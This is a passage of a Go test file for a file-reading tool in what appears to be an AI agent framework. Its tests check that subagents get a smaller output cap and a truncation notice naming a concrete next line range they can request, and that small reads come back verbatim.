		t.Fatal(err)
	}
	bare, err := tool.Execute(context.Background(), json.RawMessage(`{"path": "`+path+`"}`))
	if err != nil {
		t.Fatal(err)
	}

	if bare != root {
		t.Errorf("empty orchestrator id did not fail open to the root cap: got %d bytes, root %d bytes", len(bare), len(root))
	}
	if bare != legacyReadOutput(lines) {
		t.Errorf("empty orchestrator id diverged from HEAD behaviour")
	}
}

func TestReadFileTool_SubagentReadUsesSmallerCapWithActionableNotice(t *testing.T) {
	path, lines := readBigFile(t, "large_sub.txt", 1000)

	tool := NewReadFileTool()
	root, err := tool.Execute(readCtxWithAgent(common.MainAgentID), json.RawMessage(`{"path": "`+path+`"}`))
	if err != nil {
		t.Fatal(err)
	}

	for _, agentID := range []string{"sub-1", "coder-subagent-7"} {
		got, err := tool.Execute(readCtxWithAgent(agentID), json.RawMessage(`{"path": "`+path+`"}`))
		if err != nil {
			t.Fatal(err)
		}

		wantBody, last := fitUnder(lines, subagentMaxReadFileChars, 1)
		if !strings.HasPrefix(got, wantBody) {
			t.Errorf("%s: body is not the first %d chars' worth of lines (%d lines shown, %d chars)",
				agentID, subagentMaxReadFileChars, last, len(wantBody))
		}
		notice := got[len(wantBody):]
		if len(wantBody) > subagentMaxReadFileChars {
			t.Errorf("%s: body %d chars exceeds subagent cap %d", agentID, len(wantBody), subagentMaxReadFileChars)
		}
		if len(got) >= len(root) {
			t.Errorf("%s: subagent read %d chars is not smaller than root read %d chars", agentID, len(got), len(root))
		}
		if strings.Contains(got, "... (output truncated)") {
			t.Errorf("%s: subagent must get the actionable notice, not the root one", agentID)
		}

		// The notice has to name both range parameters, both caps, and say
		// that nothing was relocated.
		for _, want := range []string{
			`"start_line"`, `"end_line"`,
			"subagentMaxReadFileChars",
			fmt.Sprintf("%d", subagentMaxReadFileChars),
			fmt.Sprintf("%d", maxReadFileChars),
			"[[elided",
		} {
			if !strings.Contains(notice, want) {
				t.Errorf("%s: notice missing %q\nnotice: %s", agentID, want, notice)
			}
		}

		// And it has to hand back a concrete next range: the first dropped
		// line, plus an end that itself fits under the cap.
		nextStart := last + 1
		if !strings.Contains(notice, fmt.Sprintf(`"start_line": %d`, nextStart)) {
			t.Errorf("%s: notice does not name the concrete next start_line %d\nnotice: %s", agentID, nextStart, notice)
		}
		_, nextEnd := fitUnder(lines, subagentMaxReadFileChars, nextStart)
		if nextEnd <= last {
			t.Fatalf("%s: test setup: next range is empty (last=%d nextEnd=%d)", agentID, last, nextEnd)
		}
		if !strings.Contains(notice, fmt.Sprintf(`"end_line": %d`, nextEnd)) {
			t.Errorf("%s: notice does not name a next end_line that fits the cap (%d)\nnotice: %s", agentID, nextEnd, notice)
		}
		// How much was dropped must be stated in lines, and match reality.
		if !strings.Contains(notice, fmt.Sprintf("%d lines", len(lines)-last)) {
			t.Errorf("%s: notice does not state the %d dropped lines\nnotice: %s", agentID, len(lines)-last, notice)
		}

		// Following the notice's own advice must actually return more lines
		// and must not be truncated again.
		args := json.RawMessage(fmt.Sprintf(`{"path": %q, "start_line": %d, "end_line": %d}`, path, nextStart, nextEnd))
		followUp, err := tool.Execute(readCtxWithAgent(agentID), args)
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(followUp, "truncated") {
			t.Errorf("%s: the range the notice told me to read came back truncated anyway:\n%s", agentID, followUp)
		}
		if !strings.HasPrefix(followUp, fmt.Sprintf("%d|", nextStart)) {
			t.Errorf("%s: follow-up read does not start at line %d:\n%s", agentID, nextStart, followUp[:min(80, len(followUp))])
		}
		if !strings.Contains(followUp, fmt.Sprintf("%d|", nextEnd)) {
			t.Errorf("%s: follow-up read does not reach line %d", agentID, nextEnd)
		}
	}
}

func TestReadFileTool_SubagentSmallReadIsVerbatim(t *testing.T) {
	path, lines := readBigFile(t, "small_sub.txt", 100) // ~6k chars, under both caps

	body, last := fitUnder(lines, subagentMaxReadFileChars, 1)
	if last != len(lines) {
		t.Fatalf("test setup: file should fit under the subagent cap, got %d of %d lines", last, len(lines))
	}

	tool := NewReadFileTool()
	got, err := tool.Execute(readCtxWithAgent("coder-subagent-2"), json.RawMessage(`{"path": "`+path+`"}`))
	if err != nil {
		t.Fatal(err)
	}
	if got != body {
		t.Errorf("small subagent read was not verbatim: got %d chars, want %d", len(got), len(body))
	}
	if strings.Contains(got, "truncat") {
		t.Errorf("no notice expected under the cap, got: %s", got[max(0, len(got)-200):])
	}
}
